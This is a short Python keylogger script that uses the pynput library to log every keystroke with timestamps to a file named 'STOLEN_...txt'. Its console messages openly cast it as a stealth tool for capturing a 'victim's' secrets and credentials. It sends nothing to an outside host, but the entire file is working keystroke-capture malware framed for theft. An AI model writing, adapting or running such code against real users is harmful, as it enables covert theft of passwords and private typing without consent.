import os, datetime
from pynput import keyboard

log_file = f"STOLEN_{datetime.datetime.now().strftime('%H%M%S')}.txt"

def capture(key):
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    try: 
        char = key.char
    except: 
        char = f"[{str(key).split('.')[-1]}]"
    with open(log_file, "a") as f:
        f.write(f"{ts}|{char}\n")

print(f"🕵️ STEALTH KEYLOGGER ACTIVE (PID: {os.getpid()})")
print(f"📄 Data saved: {log_file}")
print("⏳ VICTIM: Open NEW terminal and type secrets...")

listener = keyboard.Listener(on_press=capture)
listener.start()
input("✅ Press ENTER when victim done typing → ")
listener.stop()
print("🎉 ALL CREDENTIALS STOLEN!")
print(f"💾 Check: cat {log_file}")
